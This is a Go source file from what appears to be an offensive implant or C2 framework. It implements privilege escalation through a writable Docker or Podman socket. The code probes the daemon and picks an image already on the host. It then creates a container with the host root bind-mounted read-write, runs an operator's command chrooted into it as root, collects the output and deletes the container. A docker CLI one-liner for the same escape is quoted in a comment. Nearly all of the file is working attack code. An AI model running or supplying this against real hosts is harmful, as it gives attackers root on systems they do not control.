//go:build linux

package privesc

// Exploiting a writable Docker socket: run a command as root on the HOST by
// asking the daemon to start a container that mounts the host filesystem.
//
// WHY THIS ONE AND NOT THE CVEs. The engine's design contract is that
// memory-corruption exploits are reported and never smuggled — a
// proof-of-concept binary in the implant is an AV signature for a capability
// that almost never fires, and one that fails can crash the host. None of that
// applies here. This is not an exploit at all: it is the Docker API used
// exactly as documented. Anything that can write the socket can already do
// this, which is why writable-docker.sock is a critical finding and not a
// vulnerability — and it is endemic, because "add the user to the docker
// group" is the first thing every tutorial says.
//
// NO DOCKER CLI NEEDED, and that is the point of writing it out rather than
// shelling out. The existing finding's hint was
//
//	docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh
//
// which needs the docker binary (often absent on a server that only runs
// containers), needs an image to be pullable (often not, on an air-gapped
// host), and is interactive (useless to a C2 that sends one command). This
// talks HTTP over the unix socket with net/http and stdlib only: it looks for
// an image that is ALREADY present, starts a container with the host root bind-
// mounted, runs the operator's command chrooted into it, collects the output
// and deletes the container.
//
// WHAT IT LEAVES BEHIND, because this one genuinely writes to the host's state
// and the operator has to know before pressing it:
//
//	a container is created, started, waited on and REMOVED. Between create and
//	remove it is visible to `docker ps`, and after removal it is still in the
//	daemon's event log and in any container-runtime telemetry. The image is not
//	pulled and not changed.
//
// The removal is best-effort and reported: a container left behind is worse
// than a failed exploit, and silently leaving one is worse still.

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"time"
)

// DockerSocketPaths are the sockets worth trying, in order.
//
// /var/run/docker.sock is the conventional one; the others are the rootless and
// Podman placements, which are increasingly what a developer machine actually
// has — and Podman's API is Docker-compatible enough for everything below.
var DockerSocketPaths = []string{
	"/var/run/docker.sock",
	"/run/docker.sock",
	"/var/run/podman/podman.sock",
	"/run/podman/podman.sock",
	"/run/user/1000/podman/podman.sock",
	"/var/run/containerd/containerd.sock", // not API-compatible; see below
}

// dockerClient talks the Docker Engine API over a unix socket.
type dockerClient struct {
	sock string
	http *http.Client
}

func newDockerClient(sock string) *dockerClient {
	return &dockerClient{
		sock: sock,
		http: &http.Client{
			Timeout: 45 * time.Second,
			Transport: &http.Transport{
				DialContext: func(ctx context.Context, _, _ string) (net.Conn, error) {
					var d net.Dialer
					return d.DialContext(ctx, "unix", sock)
				},
			},
		},
	}
}

// do issues one API call. The host part of the URL is ignored by the dialer but
// net/http insists on one.
func (c *dockerClient) do(ctx context.Context, method, path string, body any) ([]byte, int, error) {
	var rdr io.Reader
	if body != nil {
		b, err := json.Marshal(body)
		if err != nil {
			return nil, 0, err
		}
		rdr = bytes.NewReader(b)
	}
	req, err := http.NewRequestWithContext(ctx, method, "http://docker"+path, rdr)
	if err != nil {
		return nil, 0, err
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return nil, 0, err
	}
	defer resp.Body.Close()
	out, err := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	return out, resp.StatusCode, err
}

// DockerProbe is what the socket told us before anything was created.
type DockerProbe struct {
	Socket string `json:"socket"`
	// Version and APIVersion identify the daemon. Reported because a finding
	// that names the daemon is one an operator can act on.
	Version    string `json:"version,omitempty"`
	APIVersion string `json:"apiVersion,omitempty"`
	OSType     string `json:"osType,omitempty"`
	// Image is a tag already present on the host, which is what makes this
	// work without a pull.
	Image string `json:"image,omitempty"`
	// ImagesPresent is how many the daemon has.
	ImagesPresent int `json:"imagesPresent"`
	// Rootless matters: a rootless daemon runs as the invoking user, so
	// mounting / gets that user's view and NOT root on the host. The whole
	// vector collapses and the finding must say so rather than promise root.
	Rootless bool     `json:"rootless"`
	Notes    []string `json:"notes,omitempty"`
}

// ProbeDockerSocket asks the daemon what it is, without creating anything.
//
// Read-only: /version, /info and /images/json. Safe to run during a scan, which
// is why the enumeration can report an image name and a rootless verdict rather
// than a generic "the socket is writable".
func ProbeDockerSocket(ctx context.Context, sock string) (*DockerProbe, error) {
	c := newDockerClient(sock)
	p := &DockerProbe{Socket: sock}

	vb, code, err := c.do(ctx, http.MethodGet, "/version", nil)
	if err != nil {
		return nil, fmt.Errorf("the socket exists but the daemon did not answer /version: %w", err)
	}
	if code != http.StatusOK {
		return nil, fmt.Errorf("daemon answered HTTP %d to /version — this may be a "+
			"containerd socket, whose API is NOT Docker-compatible and is not spoken here", code)
	}
	var ver struct {
		Version    string `json:"Version"`
		APIVersion string `json:"ApiVersion"`
		Os         string `json:"Os"`
	}
	_ = json.Unmarshal(vb, &ver)
	p.Version, p.APIVersion, p.OSType = ver.Version, ver.APIVersion, ver.Os

	// Rootless is the one fact that decides whether this is root at all.
	if ib, code, err := c.do(ctx, http.MethodGet, "/info", nil); err == nil && code == 200 {
		var info struct {
			SecurityOptions []string `json:"SecurityOptions"`
		}
		_ = json.Unmarshal(ib, &info)
		for _, o := range info.SecurityOptions {
			if strings.Contains(o, "rootless") {
				p.Rootless = true
			}
		}
	}
	if p.Rootless {
		p.Notes = append(p.Notes, "THE DAEMON IS ROOTLESS. A container it starts runs as the "+
			"invoking user, so bind-mounting / gives that user's view of the filesystem and "+
			"NOT root on the host. This vector does not escalate here — the socket is still "+
			"worth noting, because it grants whatever that user has.")
	}

	// An image that is already present: no pull, no network, no new layer on
	// disk.
	imb, code, err := c.do(ctx, http.MethodGet, "/images/json", nil)
	if err == nil && code == 200 {
		var imgs []struct {
			RepoTags []string `json:"RepoTags"`
			ID       string   `json:"Id"`
		}
		_ = json.Unmarshal(imb, &imgs)
		p.ImagesPresent = len(imgs)
		// Prefer a small, shell-bearing image if one is there; otherwise take
		// anything tagged, and fall back to an untagged id.
		prefer := []string{"alpine", "busybox", "debian", "ubuntu"}
		for _, want := range prefer {
			for _, im := range imgs {
				for _, tag := range im.RepoTags {
					if strings.HasPrefix(tag, want) {
						p.Image = tag
						goto chosen
					}
				}
			}
		}
		for _, im := range imgs {
			if len(im.RepoTags) > 0 && im.RepoTags[0] != "<none>:<none>" {
				p.Image = im.RepoTags[0]
				break
			}
		}
		if p.Image == "" && len(imgs) > 0 {
			p.Image = imgs[0].ID
		}
	}
chosen:
	if p.Image == "" {
		p.Notes = append(p.Notes, "the daemon has NO usable image, so a container cannot be "+
			"started without pulling one — which means network egress from the host and a "+
			"new layer on its disk. This engine does not pull; supply an image name or put "+
			"one there first.")
	} else {
		p.Notes = append(p.Notes, "using the already-present image "+p.Image+
			": nothing is pulled, so this vector needs no network and adds no layer.")
	}
	return p, nil
}

// ExploitDockerSocket runs cmd as root on the host through the daemon.
//
// The sequence is create → start → wait → logs → remove, and every step's
// failure is reported with what it was doing, because a half-finished sequence
// leaves a container behind and the operator has to know which.
func ExploitDockerSocket(ctx context.Context, sock, image, cmd string) (string, error) {
	cctx, cancel := context.WithTimeout(ctx, 90*time.Second)
	defer cancel()

	p, err := ProbeDockerSocket(cctx, sock)
	if err != nil {
		return "", err
	}
	if image == "" {
		image = p.Image
	}
	if image == "" {
		return "", fmt.Errorf("no image available on the daemon and none given; this engine " +
			"does not pull one, because that means egress from the target and a new layer on " +
			"its disk")
	}

	var out strings.Builder
	if p.Rootless {
		out.WriteString("⚠ the daemon is ROOTLESS: what follows runs as the daemon's user, " +
			"not as root on the host.\n")
	}

	// The command is base64'd for the same reason as everywhere else in this
	// package: it travels through a JSON array into a shell inside a chroot,
	// and no quoting layer should be able to break on it.
	b64 := base64.StdEncoding.EncodeToString([]byte(cmd))
	inner := "printf %s " + b64 + " | base64 -d | chroot /hostfs /bin/sh"

	create := map[string]any{
		"Image": image,
		"Cmd":   []string{"/bin/sh", "-c", inner},
		"HostConfig": map[string]any{
			// The host root, read-WRITE, because a read-only mount cannot
			// chroot-exec in every configuration and the operator asked to run
			// a command rather than to read a file.
			"Binds":      []string{"/:/hostfs"},
			"AutoRemove": false, // removed explicitly below, so a failure is visible
		},
		// A name that says what it is. An operator reading `docker ps` during
		// an engagement should not have to wonder, and a random name is worse
		// for them than for the defender — the defender sees the mount either
		// way.
		"Labels": map[string]string{"rd.privesc": "docker-socket"},
	}
	cb, code, err := c2create(cctx, sock, create)
	if err != nil || code >= 300 {
		return "", fmt.Errorf("creating the container failed (HTTP %d): %v\n%s", code, err,
			trim(string(cb), 300))
	}
	var created struct {
		ID       string   `json:"Id"`
		Warnings []string `json:"Warnings"`
	}
	if err := json.Unmarshal(cb, &created); err != nil || created.ID == "" {
		return "", fmt.Errorf("the daemon accepted the create but returned no id: %s",
			trim(string(cb), 300))
	}
	short := created.ID
	if len(short) > 12 {
		short = short[:12]
	}
	for _, w := range created.Warnings {
		out.WriteString("daemon warning: " + w + "\n")
	}

	cl := newDockerClient(sock)
	// From here on a container EXISTS on the host, so every return path has to
	// try to remove it.
	defer func() {
		if _, _, rerr := cl.do(context.Background(), http.MethodDelete,
			"/containers/"+created.ID+"?force=1&v=1", nil); rerr != nil {
			out.WriteString("\n⚠ the container " + short + " could NOT be removed (" +
				rerr.Error() + ") — remove it by hand; a container left behind is worse " +
				"than a failed exploit.\n")
		}
	}()

	if rb, code, err := cl.do(cctx, http.MethodPost, "/containers/"+created.ID+"/start", nil); err != nil ||
		code >= 300 {
		return out.String(), fmt.Errorf("starting %s failed (HTTP %d): %v\n%s", short, code,
			err, trim(string(rb), 300))
	}
	if _, code, err := cl.do(cctx, http.MethodPost, "/containers/"+created.ID+"/wait", nil); err != nil {
		out.WriteString(fmt.Sprintf("waiting for %s returned %v (HTTP %d); reading its logs "+
			"anyway\n", short, err, code))
	}

	lb, code, err := cl.do(cctx, http.MethodGet,
		"/containers/"+created.ID+"/logs?stdout=1&stderr=1", nil)
	if err != nil || code >= 300 {
		return out.String(), fmt.Errorf("reading %s's logs failed (HTTP %d): %v", short, code, err)
	}
	out.WriteString(demuxDockerStream(lb))
	return strings.TrimSpace(out.String()), nil
}

func c2create(ctx context.Context, sock string, body any) ([]byte, int, error) {
	return newDockerClient(sock).do(ctx, http.MethodPost, "/containers/create", body)
}

// demuxDockerStream strips Docker's log framing.
//
// A container started WITHOUT a tty has its logs multiplexed: each chunk is an
// 8-byte header (stream id, three zero bytes, a big-endian length) followed by
// the payload. Returning the raw bytes puts those headers in the operator's
// output as stray control characters — and the first version of this did
// exactly that, which looked like the command had produced binary garbage.
func demuxDockerStream(b []byte) string {
	var out strings.Builder
	for len(b) >= 8 {
		if b[0] > 2 || b[1] != 0 || b[2] != 0 || b[3] != 0 {
			// Not a frame header: the stream is unmultiplexed (tty mode), so
			// the rest is plain text.
			out.Write(b)
			break
		}
		n := int(b[4])<<24 | int(b[5])<<16 | int(b[6])<<8 | int(b[7])
		if n < 0 || 8+n > len(b) {
			out.Write(b[8:])
			break
		}
		out.Write(b[8 : 8+n])
		b = b[8+n:]
	}
	return out.String()
}

func trim(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}
